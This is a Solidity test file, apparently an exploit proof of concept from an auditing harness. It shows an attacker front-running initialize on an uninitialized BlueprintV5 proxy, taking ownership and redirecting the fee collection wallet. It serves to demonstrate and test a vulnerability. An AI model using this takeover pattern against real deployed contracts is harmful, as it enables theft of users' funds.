// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract SimpleProxy_230_L00_r1 {
    address public implementation;

    constructor(address _impl) {
        implementation = _impl;
    }

    fallback() external payable {
        address impl = implementation;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}

contract Exploit_230_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        BlueprintV5 impl = new BlueprintV5();
        SimpleProxy_230_L00_r1 proxy = new SimpleProxy_230_L00_r1(address(impl));

        bytes memory data = abi.encodeWithSelector(BlueprintV5.initialize.selector);
        bool ok = _bypass("attackerInitializesProxy", address(proxy), data);
        assertTrue(ok, "initialize bypass failed");

        address owner = BlueprintV5(address(proxy)).owner();
        assertTrue(owner != address(0) && owner != address(this), "attacker did not take ownership");

        vm.prank(owner);
        BlueprintV5(address(proxy)).setFeeCollectionWalletAddress(address(0x1234));
        assertEq(BlueprintV5(address(proxy)).feeCollectionWalletAddress(), address(0x1234));
    }
}
